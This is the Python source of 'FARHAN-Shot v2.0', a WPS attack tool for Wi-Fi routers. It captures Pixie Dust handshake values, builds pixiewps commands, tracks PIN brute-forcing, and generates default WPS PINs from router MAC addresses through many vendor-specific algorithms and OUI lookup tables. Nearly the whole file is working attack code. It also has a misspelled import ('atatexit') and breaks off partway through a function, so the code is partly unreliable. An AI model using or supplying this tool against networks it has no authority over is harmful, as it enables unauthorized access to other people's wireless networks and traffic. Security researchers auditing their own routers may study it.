#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
FARHAN-Shot v2.0 - WPS Penetration Testing Tool
Fixed and enhanced version with improved WPS detection, PIN generation, and Pixie Dust attack logic
"""
import sys
import subprocess
import os
import tempfile
import shutil
import atatexit
import re
import codecs
import socket
import pathlib
import time
from datetime import datetime
import collections
import statistics
import csv
import hashlib
import base64
from pathlib import Path
from typing import Dict, Optional, List, Tuple
from enum import Enum, auto

# --- Inbuilt color definitions ---
red = "\033[1;31m"
green = "\033[1;32m"
yellow = "\033[1;33m"
blue = "\033[1;34m"
magenta = "\033[1;35m"
cyan = "\033[1;36m"
light_gray = "\033[1;37m"
dark_gray = "\033[1;90m"
light_red = "\033[1;91m"
light_green = "\033[1;92m"
light_yellow = "\033[1;93m"
light_blue = "\033[1;94m"
light_magenta = "\033[1;95m"
light_cyan = "\033[1;96m"
white = "\033[1;97m"
reset = "\033[0m"
bg_black = "\033[1;40m"
bg_red = "\033[1;41m"
bg_green = "\033[1;42m"
bg_yellow = "\033[1;43m"
bg_blue = "\033[1;44m"
bg_magenta = "\033[1;45m"
bg_cyan = "\033[1;46m"
bg_light_gray = "\033[1;47m"
RED = red
GREEN = green
YELLOW = yellow
BLUE = blue
MAGENTA = magenta
CYAN = cyan
LIGHT_GRAY = light_gray
DARK_GRAY = dark_gray
LIGHT_RED = light_red
LIGHT_GREEN = light_green
LIGHT_YELLOW = light_yellow
LIGHT_BLUE = light_blue
LIGHT_MAGENTA = light_magenta
LIGHT_CYAN = light_cyan
WHITE = white
RESET = reset
BG_BLACK = bg_black
BG_RED = bg_red
BG_GREEN = bg_green
BG_YELLOW = bg_yellow
BG_BLUE = bg_blue
BG_MAGENTA = bg_magenta
BG_CYAN = bg_cyan
BG_LIGHT_GRAY = bg_light_gray
bold = "\033[1m"
dim = "\033[2m"
underline = "\033[4m"
blink = "\033[5m"
reverse = "\033[7m"
hidden = "\033[8m"
# --- End of inbuilt color definitions ---

# ── Banner integrity protection 
_BANNER_DATA = (
    b'CntZfSA9PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PXtSfQp7WX0gWypd'
    b'e1J9IHtDfVRvb2wgICAgIDp7Un0ge0d9RkFSSEFOLVNob3R7Un0Ke1l9IFsqXXtSfSB7Q31WZXJz'
    b'aW9uICA6e1J9IHtHfTIuMC4xe1J9CntZfSBbKl17Un0ge0N9QXV0aG9yICAgOntSfSB7R31GQVJI'
    b'QU57Un0Ke1l9IFsqXXtSfSB7Q31HaXRodWIgICA6e1J9IHtHfWdpdGh1Yi5jb20vR3RhamlzYW57'
    b'Un0Ke1l9IFsqXXtSfSB7Q31CYXNlZCBvbiA6e1J9IHtHfU9uZVNob3QgMC4wLjIgKGMpIDIwMTcg'
    b'cm9mbDBye1J9CntZfSA9PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PXtS'
    b'fQo='
)
_BANNER_SIG = 'a4e47ecde650ebd312b390778f78fc2dd81666ec71a85508e0ca6ff5c7cf6d35'


def _verify_banner_integrity():
    """Verify that the banner developer info has not been tampered with."""
    raw = base64.b64decode(_BANNER_DATA)
    if hashlib.sha256(raw).hexdigest() != _BANNER_SIG:
        print(f"{red}[!] Integrity check failed: developer information has been tampered with.{reset}")
        sys.exit(1)


def _load_banner():
    """Decode, verify, and return the coloured banner string."""
    _verify_banner_integrity()
    raw = base64.b64decode(_BANNER_DATA)
    return raw.decode().format(Y=yellow, G=green, C=cyan, R=reset)
# ── End banner protection ───────

ok = f'{green}[{white}+{green}]{reset}'
err = f'{red}[{white}-{red}]{reset}'
ask = f'{cyan}[{white}?{cyan}]{reset}'
info = f'{blue}[{white}i{blue}]{reset}'
warn = f'{yellow}[{white}!{yellow}]{reset}'
p_status = f'{green}[{white}P{green}]{reset}'


# 
# WPS STATE ENUM AND CLASSIFICATION
# 

class WPSState(Enum):
    """Enumeration of all possible WPS states for accurate detection."""
    UNKNOWN = auto()
    WPS_ENABLED = auto()
    WPS_DISABLED = auto()
    WPS_LOCKED_TEMPORARY = auto()      # Temporarily locked (rate-limiting)
    WPS_LOCKED_PERMANENT = auto()      # Permanently locked after too many failures
    WPS_PBC_MODE = auto()               # Push Button Configuration mode
    WPS_NOT_SUPPORTED = auto()          # WPS not supported by AP
    WPS_PIXIE_VULNERABLE = auto()       # Possibly vulnerable to Pixie Dust
    WPS_RATE_LIMITED = auto()           # WPS rate-limited (slow responses)


class WPSRouterClassifier:
    """
    Classifies router behavior based on WPS handshake responses.
    Helps determine if router is safe/weak/patched against WPS attacks.
    """
    
    @staticmethod
    def classify(wps_state: WPSState, last_m_message: int, response_times: List[float]) -> str:
        """
        Classify router security posture based on WPS behavior.
        
        Args:
            wps_state: Current WPS state
            last_m_message: Last M-message received in handshake
            response_times: List of response times for timing analysis
            
        Returns:
            Classification: 'safe', 'weak', or 'patched'
        """
        if wps_state == WPSState.WPS_DISABLED:
            return 'safe'
        
        if wps_state == WPSState.WPS_LOCKED_PERMANENT:
            return 'safe'
        
        if wps_state == WPSState.WPS_NOT_SUPPORTED:
            return 'safe'
        
        # Check for rate-limiting (slow responses indicate active protection)
        if response_times:
            avg_time = sum(response_times) / len(response_times)
            if avg_time > 5.0:  # More than 5 seconds average
                return 'patched'
        
        # Routers that respond but don't complete M4 are often patched
        if last_m_message < 4 and last_m_message > 0:
            return 'patched'
        
        # Routers with WPS enabled and responding normally might be vulnerable
        if wps_state == WPSState.WPS_ENABLED and last_m_message >= 4:
            return 'weak'
        
        if wps_state == WPSState.WPS_PIXIE_VULNERABLE:
            return 'weak'
        
        return 'unknown'


# 
# DATA CLASSES
# 

class PixiewpsData:
    """Stores Pixie Dust attack cryptographic data."""
    
    def __init__(self):
        self.clear()
    
    def clear(self):
        """Reset all cryptographic values."""
        self.pke = ''          # DH public key from enrollee
        self.pkr = ''          # DH public key from registrar
        self.e_nonce = ''     # Enrollee nonce
        self.authkey = ''      # Authentication key
        self.e_hash1 = ''     # Enrollee hash 1
        self.e_hash2 = ''     # Enrollee hash 2
        self.last_update = time.time()
    
    def got_all(self) -> bool:
        """Check if all required fields for Pixie Dust are captured."""
        return all([
            self.pke,      # 192 bytes * 2 = 384 hex chars
            self.pkr,      # 192 bytes * 2 = 384 hex chars
            self.e_nonce,  # 16 bytes * 2 = 32 hex chars
            self.authkey,  # 32 bytes * 2 = 64 hex chars
            self.e_hash1,  # 32 bytes * 2 = 64 hex chars
            self.e_hash2   # 32 bytes * 2 = 64 hex chars
        ])
    
    def get_missing_fields(self) -> List[str]:
        """Return list of missing fields for debugging."""
        missing = []
        if not self.pke:
            missing.append('PKE (Enrollee public key)')
        if not self.pkr:
            missing.append('PKR (Registrar public key)')
        if not self.e_nonce:
            missing.append('E-Nonce (Enrollee nonce)')
        if not self.authkey:
            missing.append('AuthKey (Authentication key)')
        if not self.e_hash1:
            missing.append('E-Hash1 (First enrollee hash)')
        if not self.e_hash2:
            missing.append('E-Hash2 (Second enrollee hash)')
        return missing
    
    def get_pixie_cmd(self, full_range: bool = False) -> str:
        """Build pixiewps command with all captured data."""
        cmd_parts = ['pixiewps']
        
        if self.pke:
            cmd_parts.extend(['--pke', self.pke])
        if self.pkr:
            cmd_parts.extend(['--pkr', self.pkr])
        if self.e_nonce:
            cmd_parts.extend(['--e-nonce', self.e_nonce])
        if self.authkey:
            cmd_parts.extend(['--authkey', self.authkey])
        if self.e_hash1:
            cmd_parts.extend(['--e-hash1', self.e_hash1])
        if self.e_hash2:
            cmd_parts.extend(['--e-hash2', self.e_hash2])
        
        if full_range:
            cmd_parts.append('--force')
        
        return ' '.join(cmd_parts)


class ConnectionStatus:
    """Tracks WPS connection status and handshake progress."""
    
    def __init__(self):
        self.clear()
    
    def clear(self):
        """Reset all status values."""
        self.status = ''              # Current status string
        self.bssid = ''              # Target BSSID
        self.essid = ''              # Target ESSID
        self.wpa_psk = ''            # Recovered WPA PSK
        self.last_m_message = 0      # Last M-message received
        self.wps_state = WPSState.UNKNOWN
        self.rate_limit_detected = False
        self.lock_detected = False
        self.response_times = []     # Track response timing
        self.last_response_time = time.time()
        self.phase = 'idle'          # Current phase: idle, scanning, associating, authenticating, wps_exchange
    
    def update_response_time(self):
        """Record response time for timing analysis."""
        current = time.time()
        elapsed = current - self.last_response_time
        self.response_times.append(elapsed)
        self.last_response_time = current
        
        # Detect rate-limiting (responses > 3 seconds)
        if elapsed > 3.0 and self.status not in ['WPS_FAIL', 'WSC_NACK', 'GOT_PSK']:
            self.rate_limit_detected = True
            self.wps_state = WPSState.WPS_RATE_LIMITED
    
    def isFirstHalfValid(self) -> bool:
        """Check if first half of WPS PIN was validated (M5 or higher)."""
        return self.last_m_message >= 5
    
    def get_wps_state_description(self) -> str:
        """Get human-readable WPS state description."""
        descriptions = {
            WPSState.UNKNOWN: 'Unknown',
            WPSState.WPS_ENABLED: 'WPS Enabled',
            WPSState.WPS_DISABLED: 'WPS Disabled',
            WPSState.WPS_LOCKED_TEMPORARY: 'WPS Temporarily Locked',
            WPSState.WPS_LOCKED_PERMANENT: 'WPS Permanently Locked',
            WPSState.WPS_PBC_MODE: 'WPS Push Button Mode',
            WPSState.WPS_NOT_SUPPORTED: 'WPS Not Supported',
            WPSState.WPS_PIXIE_VULNERABLE: 'Possibly Pixie Dust Vulnerable',
            WPSState.WPS_RATE_LIMITED: 'WPS Rate Limited'
        }
        return descriptions.get(self.wps_state, 'Unknown')


class BruteforceStatus:
    """Tracks bruteforce progress and statistics."""
    
    def __init__(self):
        self.clear()
    
    def clear(self):
        """Reset bruteforce status."""
        self.mask = '0000'
        self.pin = '00000000'
        self.attempts = 0
        self.last_pin = ''
        self.rate_limit_count = 0
        self.last_attempt_time = time.time()
        self.attempts_times = []
        self.counter = 0
        self.statistics_period = 10
    
    def registerAttempt(self, pin: str):
        """Register a bruteforce attempt."""
        self.attempts += 1
        self.last_pin = pin
        self.counter += 1
        current_time = time.time()
        self.attempts_times.append(current_time - self.last_attempt_time)
        self.last_attempt_time = current_time
        
        if self.counter == self.statistics_period:
            self.counter = 0
            self.display_status()
    
    def display_status(self):
        """Display current bruteforce statistics."""
        if not self.attempts_times:
            return
        
        avg_time = sum(self.attempts_times) / len(self.attempts_times)
        success_rate = (self.attempts / max(1, len(self.attempts_times))) * 100
        
        print(f"{info} Bruteforce Progress:")
        print(f"    Attempts: {self.attempts}")
        print(f"    Current PIN: {self.last_pin}")
        print(f"    Avg time/PIN: {avg_time:.2f}s")
        print(f"    Rate limit count: {self.rate_limit_count}")


# 
# WPS PIN GENERATOR CLASS
# 

class WPSpin:
    """WPS PIN generator with multiple algorithm support."""
    
    def __init__(self):
        # Algorithm mode constants
        self.ALGO_MAC = 0
        self.ALGO_EMPTY = 1
        self.ALGO_STATIC = 2
        self.ALGO_STATIC_DB = 3
        self.ALGO_MACSN = 4
        
        # Initialize algorithm dictionary
        self._init_algos()
        
        # Load CSV PIN database
        self._load_csv_pins()
    
    def _init_algos(self):
        """Initialize all PIN generation algorithms."""
        self.algos = {
            # Basic MAC-based algorithms
            'pin24': {'name': '24-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin24},
            'pin28': {'name': '28-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin28},
            'pin32': {'name': '32-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin32},
            'pinDLink': {'name': 'D-Link PIN', 'mode': self.ALGO_MAC, 'gen': self.pinDLink},
            'pinDLink1': {'name': 'D-Link PIN +1', 'mode': self.ALGO_MAC, 'gen': self.pinDLink1},
            'pinASUS': {'name': 'ASUS PIN', 'mode': self.ALGO_MAC, 'gen': self.pinASUS},
            'pinAirocon': {'name': 'Airocon Realtek', 'mode': self.ALGO_MAC, 'gen': self.pinAirocon},
            'pinEmpty': {'name': 'Empty PIN', 'mode': self.ALGO_EMPTY, 'gen': lambda mac: ''},
            'pinTrendNet': {'name': 'TrendNet', 'mode': self.ALGO_MAC, 'gen': self.pinTrendNet},
            'pinEasybox': {'name': 'EasyBox', 'mode': self.ALGO_MAC, 'gen': self.pinEasybox},
            'pinArris': {'name': 'Arris', 'mode': self.ALGO_MAC, 'gen': self.pinArris},
            
            # Static PIN algorithms
            'pinCisco': {'name': 'Cisco', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 1234567},
            'pinBrcm1': {'name': 'Broadcom 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 2017252},
            'pinBrcm2': {'name': 'Broadcom 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4626484},
            'pinBrcm3': {'name': 'Broadcom 3', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 7622990},
            'pinBrcm4': {'name': 'Broadcom 4', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6232714},
            'pinBrcm5': {'name': 'Broadcom 5', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 1086411},
            'pinBrcm6': {'name': 'Broadcom 6', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3195719},
            'pinRealtek1': {'name': 'Realtek 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9566146},
            'pinRealtek2': {'name': 'Realtek 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9571911},
            'pinRealtek3': {'name': 'Realtek 3', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4856371},
            'pinEdimax': {'name': 'Edimax', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3561153},
            'pinThomson': {'name': 'Thomson', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6795814},
            
            # CSV database-backed PINs
            'pinGeneric': {'name': 'Static (DB)', 'mode': self.ALGO_STATIC_DB, 'gen': lambda mac: '', 'static': []},
            
            # Extended 3WiFi algorithms
            'pin36': {'name': '36-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin36},
            'pin40': {'name': '40-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin40},
            'pin44': {'name': '44-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin44},
            'pin48': {'name': '48-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin48},
            
            # Byte-reversal variants
            'pin24rh': {'name': 'Reverse-byte 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rh},
            'pin32rh': {'name': 'Reverse-byte 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rh},
            'pin48rh': {'name': 'Reverse-byte 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rh},
            
            # Nibble-reversal variants
            'pin24rn': {'name': 'Reverse-nibble 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rn},
            'pin32rn': {'name': 'Reverse-nibble 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rn},
            'pin48rn': {'name': 'Reverse-nibble 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rn},
            
            # Bit-reversal variants
            'pin24rb': {'name': 'Reverse-bits 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rb},
            'pin32rb': {'name': 'Reverse-bits 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rb},
            'pin48rb': {'name': 'Reverse-bits 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rb},
            
            # NIC arithmetic
            'pinInvNIC': {'name': 'Inv NIC to PIN', 'mode': self.ALGO_MAC, 'gen': self.pinInvNIC},
            'pinNIC2': {'name': 'NIC * 2', 'mode': self.ALGO_MAC, 'gen': self.pinNIC2},
            'pinNIC3': {'name': 'NIC * 3', 'mode': self.ALGO_MAC, 'gen': self.pinNIC3},
            
            # OUI + NIC arithmetic
            'pinOUIaddNIC': {'name': 'OUI + NIC', 'mode': self.ALGO_MAC, 'gen': self.pinOUIaddNIC},
            'pinOUIsubNIC': {'name': 'OUI - NIC', 'mode': self.ALGO_MAC, 'gen': self.pinOUIsubNIC},
            'pinOUIxorNIC': {'name': 'OUI ^ NIC', 'mode': self.ALGO_MAC, 'gen': self.pinOUIxorNIC},
            
            # MAC+SN algorithms
            'pinBelkin': {'name': 'Belkin', 'mode': self.ALGO_MACSN, 'gen': self.pinBelkin},
            'pinEasyBoxDSL': {'name': 'EasyBox DSL', 'mode': self.ALGO_MACSN, 'gen': self.pinEasyBoxDSL},
            'pinLivebox': {'name': 'Livebox Arcadyan', 'mode': self.ALGO_MACSN, 'gen': self.pinLivebox},
        }
    
    def _load_csv_pins(self):
        """Load PINs from pins.csv database."""
        try:
            pins_csv = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'pins.csv')
            if os.path.exists(pins_csv):
                with open(pins_csv, newline='') as csvfile:
                    reader = csv.reader(csvfile)
                    for row in reader:
                        if len(row) >= 2:
                            self.algos['pinGeneric']['static'].append(row[0])
        except Exception as e:
            print(f"{warn} Failed to load pins.csv: {e}")
    
    @staticmethod
    def checksum(pin: int) -> int:
        """
        Standard WPS checksum algorithm.
        Calculates the checksum digit for a 7-digit PIN.
        """
        accum = 0
        pin_copy = pin
        for i in range(7):
            accum += 3 * (pin_copy % 10)
            pin_copy //= 10
            accum += pin_copy % 10
            pin_copy //= 10
        return (10 - accum % 10) % 10
    
    def generate(self, algo: str, mac) -> str:
        """
        Generate WPS PIN using specified algorithm.
        
        Args:
            algo: Algorithm identifier
            mac: MAC address (NetworkAddress object or string)
            
        Returns:
            8-digit WPS PIN string
        """
        if isinstance(mac, str):
            mac = NetworkAddress(mac)
        
        if algo not in self.algos:
            raise ValueError(f'{err} Invalid WPS PIN algorithm: {algo}')
        
        algo_entry = self.algos[algo]
        
        # Handle MAC+SN algorithms
        if algo_entry['mode'] == self.ALGO_MACSN:
            pin = algo_entry['gen'](mac, '')
        else:
            pin = algo_entry['gen'](mac)
        
        # Handle string results (already formatted)
        if isinstance(pin, str):
            return pin
        
        # Handle empty PINs
        if pin == '' or pin is None:
            return ''
        
        # Calculate PIN with checksum
        try:
            pin = int(pin) % 10000000
            pin_str = str(pin).zfill(7) + str(self.checksum(pin))
            return pin_str
        except (ValueError, TypeError):
            return ''
    
    def getAll(self, mac, get_static: bool = True) -> List[Dict]:
        """Get all possible PINs for a MAC address."""
        res = []
        for algo_id, algo in self.algos.items():
            if algo['mode'] == self.ALGO_STATIC_DB:
                continue
            if algo['mode'] == self.ALGO_STATIC and not get_static:
                continue
            
            pin = self.generate(algo_id, mac)
            if pin:
                res.append({
                    'id': algo_id,
                    'name': algo['name'],
                    'pin': pin
                })
        return res
    
    def getSuggested(self, mac) -> List[Dict]:
        """Get suggested PINs based on MAC OUI matching."""
        algos = self._suggest(mac)
        res = []
        
        for algo_id in algos:
            algo = self.algos[algo_id]
            
            if algo['mode'] == self.ALGO_STATIC_DB:
                # Expand CSV-backed static PINs
                for static_pin in self.algos['pinGeneric']['static']:
                    if static_pin:
                        res.append({
                            'id': 'pinGeneric',
                            'name': 'Static PIN (DB)',
                            'pin': static_pin
                        })
            elif algo['mode'] == self.ALGO_STATIC:
                pin = self.generate(algo_id, mac)
                if pin:
                    res.append({
                        'id': algo_id,
                        'name': f'Static PIN - {algo["name"]}',
                        'pin': pin
                    })
            else:
                pin = self.generate(algo_id, mac)
                if pin:
                    res.append({
                        'id': algo_id,
                        'name': algo['name'],
                        'pin': pin
                    })
        
        # Clear CSV cache
        self.algos['pinGeneric']['static'].clear()
        return res
    
    def getSuggestedList(self, mac) -> List[str]:
        """Get suggested PINs as a simple list."""
        algos = self._suggest(mac)
        res = []
        
        for algo_id in algos:
            algo = self.algos[algo_id]
            
            if algo['mode'] == self.ALGO_STATIC_DB:
                res.extend(p for p in self.algos['pinGeneric']['static'] if p)
            else:
                pin = self.generate(algo_id, mac)
                if pin:
                    res.append(pin)
        
        self.algos['pinGeneric']['static'].clear()
        return res
    
    def getLikely(self, mac) -> Optional[str]:
        """Get most likely PIN for MAC address."""
        pins = self.getSuggestedList(mac)
        return pins[0] if pins else None
    
    def append_from_pin_csv(self, pin_file_path: str, mac: str):
        """Load static PINs from pins.csv for the given MAC prefix."""
        try:
            mac_clean = mac.replace(':', '').upper()
            with open(pin_file_path, newline='') as csvfile:
                reader = csv.reader(csvfile)
                for row in reader:
                    if len(row) >= 2:
                        prefix_clean = row[1].replace(':', '').upper()
                        if mac_clean.startswith(prefix_clean):
                            self.algos['pinGeneric']['static'].append(row[0])
        except FileNotFoundError:
            pass
    
    def _suggest(self, mac: str) -> List[str]:
        """Get suggested algorithms based on MAC OUI."""
        # Load CSV PINs
        pins_csv = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'pins.csv')
        self.append_from_pin_csv(pins_csv, mac)
        
        mac_clean = mac.replace(':', '').upper()
        
        # Algorithm OUI masks
        algorithms = {
            'pin24': ('04BF6D', '0E5D4E', '107BEF', '14A9E3', '28285D', '2A285D', '32B2DC', '381766',
                     '404A03', '4E5D4E', '5067F0', '5CF4AB', '6A285D', '8E5D4E', 'AA285D', 'B0B2DC',
                     'C86C87', 'CC5D4E', 'CE5D4E', 'EA285D', 'E243F6', 'EC43F6', 'EE43F6', 'F2B2DC',
                     'FCF528', 'FEF528', '4C9EFF', '0014D1', 'D8EB97', '1C7EE5', '84C9B2', 'FC7516'),
            'pin28': ('200BC7', '4846FB', 'D46AA8', 'F84ABF'),
            'pin32': ('000726', 'D8FEE3', 'FC8B97', '1062EB', '1C5F2B', '48EE0C', '802689', '908D78',
                     'E8CC18', '2CAB25', '10BF48', '14DAE9', '3085A9', '50465D', '5404A6', 'C86000'),
            'pinDLink': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'A0AB1B', 'B8A386', 'C0A0BB', 'CCB255', 'FC7516'),
            'pinDLink1': ('0018E7', '00195B', '001CF0', '001E58', '002191', '0022B0', '002401', '00265A'),
            'pinASUS': ('049226', '04D9F5', '08606E', '107B44', '10BF48', '10C37B', '14DDA9', '1C872C',
                       '2C56DC', '305A3A', '382C4A', '38D547', '40167E', '50465D', '54A050', '704D7B',
                       '74D02B', '7824AF', '88D7F6', '9C5C8E', 'AC220B', 'AC9E17', 'B06EBF', 'BCEE7B'),
            'pinTrendNet': ('0014D1', '001FD0', 'C87F54', '4CAEDE'),
            'pinEasybox': ('00223F', '0016E8', 'BCF685', 'C0E6C7', 'EC43F6'),
            'pinArris': ('0016B6', 'AC8874', '1CC5D6', '001BC0'),
            'pinBelkin': ('08863B', '94103E', 'B4750E', 'C05627', 'EC1A59'),
            'pinEasyBoxDSL': ('00264D', '38229D', '7C4FB5'),
            'pinLivebox': ('1883BF', '488D36', '4C09D4', '507E5D', '5CDC96', '743170', '849CA6', '880355'),
        }
        
        res = []
        for algo_id, masks in algorithms.items():
            if mac_clean.startswith(masks):
                res.append(algo_id)
        
        # Add CSV-sourced PINs if available
        if self.algos['pinGeneric']['static']:
            res.append('pinGeneric')
        
        return res
    
    # ── PIN Generation Algorithms ────────────────────────────────────────────
    
    def pin24(self, mac):
        return mac.integer & 0xFFFFFF
    
    def pin28(self, mac):
        return mac.integer & 0xFFFFFFF
    
    def pin32(self, mac):
        return mac.integer % 0x100000000
    
    def pin36(self, mac):
        return mac.integer % 0x1000000000
    
    def pin40(self, mac):
        return mac.integer % 0x10000000000
    
    def pin44(self, mac):
        return mac.integer % 0x100000000000
    
    def pin48(self, mac):
        return mac.integer
    
    def pinDLink(self, mac):
        """D-Link WPS PIN algorithm."""
        nic = mac.integer & 0xFFFFFF
        pin = nic ^ 0x55AA55
        pin ^= (((pin & 0xF) << 4) + ((pin & 0xF) << 8) + ((pin & 0xF) << 12) +
                ((pin & 0xF) << 16) + ((pin & 0xF) << 20))
        pin %= 10000000
        if pin < 1000000:
            pin += ((pin % 9) * 1000000) + 1000000
        return pin
    
    def pinDLink1(self, mac):
        """D-Link +1 PIN algorithm."""
        mac.integer += 1
        return self.pinDLink(mac)
    
    def pinASUS(self, mac):
        """ASUS WPS PIN algorithm."""
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ''
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)
    
    def pinAirocon(self, mac):
        """Airocon/Realtek WPS PIN algorithm."""
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ((b[0] + b[1]) % 10) + (((b[5] + b[0]) % 10) * 10) + (((b[4] + b[5]) % 10) * 100) + \
              (((b[3] + b[4]) % 10) * 1000) + (((b[2] + b[3]) % 10) * 10000) + \
              (((b[1] + b[2]) % 10) * 100000) + (((b[0] + b[1]) % 10) * 1000000)
        return pin
    
    def pinTrendNet(self, bssid):
        """TrendNet WPS PIN algorithm."""
        try:
            last_3 = bssid.string.replace(':', '')[-6:]
            merge = last_3[4:] + last_3[2:4] + last_3[:2]
            string = int(merge, 16) % 10000000
            pin = 10 * string
            return f"{pin + self.checksum(pin):08d}"
        except ValueError:
            return "12345670"
    
    def pinEasybox(self, bssid):
        """EasyBox (Arcadyan) WPS PIN algorithm."""
        try:
            last_two = bssid.string.replace(':', '')[-4:]
            sn = int(last_two, 16)
            snstr = f"{sn:05d}"
            
            mac = [int(c, 16) for c in last_two]
            sn_digits = [int(c) for c in snstr[1:]]
            
            k1 = (sum(sn_digits[:2]) + sum(mac[2:])) % 16
            k2 = (sum(sn_digits[2:]) + sum(mac[:2])) % 16
            
            hpin = [
                k1 ^ sn_digits[3],
                k1 ^ sn_digits[2],
                k2 ^ mac[1],
                k2 ^ mac[2],
                mac[2] ^ sn_digits[3],
                mac[3] ^ sn_digits[2],
                k1 ^ sn_digits[1]
            ]
            
            hpin_str = ''.join(f"{x: X}" for x in hpin)
            hpinint = int(hpin_str, 16) % 10000000
            return f"{hpinint:07d}{self.checksum(hpinint)}"
        except ValueError:
            return "12345670"
    
    def pinArris(self, bssid):
        """Arris WPS PIN algorithm using Fibonacci."""
        def fib_gen(n, memo={}):
            if n in memo:
                return memo[n]
            if n in (0, 1, 2):
                return 1
            memo[n] = fib_gen(n - 1, memo) + fib_gen(n - 2, memo)
            return memo[n]
        
        macs = bssid.string.split(":")
        array_macs = [int(mac, 16) for mac in macs]
        
        fibnum = []
        for i, mac in enumerate(array_macs):
            adjusted_mac = mac
            counter = 0
            
            if adjusted_mac > 30:
                while adjusted_mac > 31:
                    adjusted_mac -= 16
                    counter += 1
            
            if counter == 0 and adjusted_mac < 3:
                adjusted_mac = sum(array_macs) - adjusted_mac
                adjusted_mac &= 0xff
                adjusted_mac = (adjusted_mac % 28) + 3
            
            fibnum.append(fib_gen(adjusted_mac) + (fib_gen(counter) if counter else 0))
        
        fibsum = sum(fib * fib_gen(i + 16) for i, fib in enumerate(fibnum)) + sum(array_macs)
        fibsum = (fibsum % 10000000 * 10) + self.checksum(fibsum)
        return f"{fibsum:08d}"
    
    # Reverse variants
    def pin24rh(self, mac):
        s = format(mac.integer & 0xFFFFFF, '06X')
        return int(s[4:6] + s[2:4] + s[0:2], 16)
    
    def pin32rh(self, mac):
        s = format(mac.integer % 0x100000000, '08X')
        return int(s[6:8] + s[4:6] + s[2:4] + s[0:2], 16)
    
    def pin48rh(self, mac):
        s = format(mac.integer, '012X')
        return int(s[10:12] + s[8:10] + s[6:8] + s[4:6] + s[2:4] + s[0:2], 16)
    
    # Nibble reversal
    def pin24rn(self, mac):
        s = format(mac.integer & 0xFFFFFF, '06X')
        return int(s[::-1], 16)
    
    def pin32rn(self, mac):
        s = format(mac.integer % 0x100000000, '08X')
        return int(s[::-1], 16)
    
    def pin48rn(self, mac):
        s = format(mac.integer, '012X')
        return int(s[::-1], 16)
    
    # Bit reversal
    def pin24rb(self, mac):
        b = format(mac.integer & 0xFFFFFF, '024b')
        return int(b[::-1], 2)
    
    def pin32rb(self, mac):
        b = format(mac.integer % 0x100000000, '032b')
        return int(b[::-1], 2)
    
    def pin48rb(self, mac):
        b = format(mac.integer, '048b')
        return int(b[::-1], 2)
    
    # NIC arithmetic
    def pinInvNIC(self, mac):
        return (~mac.integer) & 0xFFFFFF
    
    def pinNIC2(self, mac):
        return (mac.integer & 0xFFFFFF) * 2
    
    def pinNIC3(self, mac):
        return (mac.integer & 0xFFFFFF) * 3
    
    # OUI arithmetic
    def pinOUIaddNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        return (oui + nic) % 0x1000000
    
    def pinOUIsubNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        if nic < oui:
            return oui - nic
        return (oui + 0x1000000 - nic) & 0xFFFFFF
    
    def pinOUIxorNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        return oui ^ nic
    
    # MAC+SN algorithms (Arcadyan/Vodafone)
    def pinBelkin(self, mac, sn=''):
        return self._algo_dsl_mac_sn(mac.integer, sn, {
            'bk1': 60, 'bk2': 195, 'k1': 0, 'k2': 0, 'pin': 0, 'xor': 0, 'sub': 0
        })
    
    def pinEasyBoxDSL(self, mac, sn=''):
        return self._algo_dsl_mac_sn(mac.integer, sn, {
            'bk1': 64, 'bk2': 208, 'k1': 0, 'k2': 0, 'pin': 0, 'xor': 0, 'sub': 0
        })
    
    def pinLivebox(self, mac, sn=''):
        return self._algo_dsl_mac_sn(mac.integer, sn, {
            'bk1': 67, 'bk2': 172, 'k1': 0, 'k2': 0, 'pin': 0, 'xor': 0, 'sub': 0
        })
    
    @staticmethod
    def _algo_dsl_mac_sn(mac_int, sn='', init=None):
        """Universal Arcadyan/Vodafone DSL PIN algorithm."""
        if init is None:
            init = {}
        
        if not sn:
            sn = ''
        
        sn = sn.zfill(4) if len(sn) < 4 else sn[-4:]
        
        sn_nibbles = []
        for c in sn:
            try:
                sn_nibbles.append(int(c, 16))
            except ValueError:
                sn_nibbles.append(0)
        
